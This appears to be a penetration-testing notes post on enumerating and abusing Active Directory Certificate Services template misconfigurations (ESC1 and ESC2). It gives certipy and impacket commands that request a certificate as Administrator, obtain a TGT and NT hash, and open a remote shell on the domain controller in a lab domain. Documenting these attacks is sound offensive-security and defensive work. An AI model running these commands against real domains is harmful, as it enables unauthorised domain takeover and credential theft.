---
title: "AD CS Enum and Attacks"
date: 2026-12-21
tags: [AD]
---

Active Directory Certificate Services (AD CS) is a Windows Server role for issuing and managing public key infrastructure (PKI) certificates used in secure communication and authentication protocols.

Many times for CTFs or HTB machines, the AD CS server is installed on the DC, however, most of the time the services will be installed on an independent server. 

The existence of a `Cert Publishers` group is often indicates the presence of an AD CS server. Use `net group`, `net localgroup` or other enumeration tools to verify.

```powershell
PS C:\Tools> net localgroup "Cert Publishers"
Alias name     Cert Publishers
Comment        Members of this group are permitted to publish certificates to the directory

Members

-------------------------------------------------------------------------------
LAB-DC$
The command completed successfully.
```


## ESC1

> [!NOTE]
> The primary misconfiguration for ESC1 is the possibility of supplying an alternative user in the certificate request.

If a certificate template allows for including a subjectAltName (SAN) different from the user making the certificate request (CSR), we can request a certificate as any user in the domain.

### Abuse Requirements

1. The Enterprise CA grants enrollment rights to low-privileged users
2. Manager approval is turned off
3. No authorized signatures required
4. The security descriptor of the certificate template is excessively permissive, allowing low-privileged users to enroll for certificates
5. The certificate template defines EKUs that enable authentication
6. The certificate template allows users to specify a subjectAltName (SAN) in the CSR.

### Enumeration
<!-- tool: certipy -->
We can find vulnerable templates using `certipy`:

```bash
$ certipy find -u 'blwasp@lab.local' -p 'Password123!' -dc-ip <dc ip address> -vulnerable -stdout
```

In the example below, the template ESC1 is vulnerable.

```bash
    [!] Vulnerabilities
      ESC1                              : 'LAB.LOCAL\\Domain Users' can enroll, enrollee supplies subject and template allows client authentication
```

Sometimes we may find a template that is vulnerable but the Enrollment Rights don't include Domain Users. However, it may contain another group that we do have an account with access to enroll.


### ESC1 Abuse

Now that we have a vulnerable template and a user with Enrollment Rights, we can request a certificate and include the SAN using certipy (or whatever tool you you'd like).

#### Request certificate with alternate SAN

```bash
$ certipy req -u 'mike.user@lab.local' -p 'Password123!' -dc-ip 10.10.10.1 -target-ip 10.10.10.5  -ca lab-LAB-DC-CA -template ESC1 -upn Administrator`
```

This command will generate a file name `administrator.pfx`, which we can use to authenticate as Administrator.

#### Certificate Authentication

```bash
$ certipy auth -pfx administrator.pfx -username administrator -domain lab.local -dc-ip 10.10.10.1
```

This will give us a TGT saved in administrator.ccache, it may also give us the NT hash of the Administrator account.

Now let's log in with wmiexec:
<!-- tool: wmiexec -->

```bash
❯ KRB5CCNAME=administrator.ccache \
impacket-wmiexec -k -no-pass \
-dc-ip 10.10.10.1 \
-target-ip 10.10.10.5 \
LAB.LOCAL/Administrator@lab-dc.lab.local
```


## ESC2

A template is vulnerable to ESC2 if it specifies Any Purpose EKU or no EKU, since both let the resulting certificate be used for any purpose (client auth, server auth, code signing, etc).

If the template also allows a SAN in the CSR, it's exploitable the same way as ESC1.

If it doesn't allow a SAN, it can instead be used to request a certificate on behalf of another user.

A no-EKU template is effectively a subordinate CA certificate, which can sign new certs. It can't be used for domain authentication unless that subordinate CA is listed in NTAuthCertificates (it isn't, by default). But it can still mint certificates with any EKU and arbitrary values, which opens the door to plenty of other abuse.

### Abuse Requirements

1. The Enterprise CA must provide enrollment rights to low-privileged users
2. Manager approval is turned off
3. No authorized signatures are necessary
4. The security descriptor of the certificate template must be excessively permissive, allowing low-privileged users to enroll for certificates
5. The certificate template should define Any Purpose Key Usage or have no Extended Key Usage specified.

### ESC2 Abuse

Now that we know we can add an alternate user in the CSR, we can use Certipy to request a new certificate using an alternate SAN using a vulnerable template.

```bash
$ certipy req -u 'mike.user@labl.local' -p 'Password123!' -dc-ip 10.10.10.1 -ca lab-LAB-DC-CA -template ESC2 -upn 'Administrator'
```

Now we can use the certificate to authenticate like we did with ESC1:

```bash
$ certipy auth -pfx administrator.pfx -username administrator -domain lab.local -dc-ip 10.10.10.1
```

With our TGT we can now log in to the DC or whaterver else we would like to as administrator:

```bash
$ KRB5CCNAME=administrator.ccache impacket-smbexec -k -no-pass LAB-DC.LAB.LOCAL
```


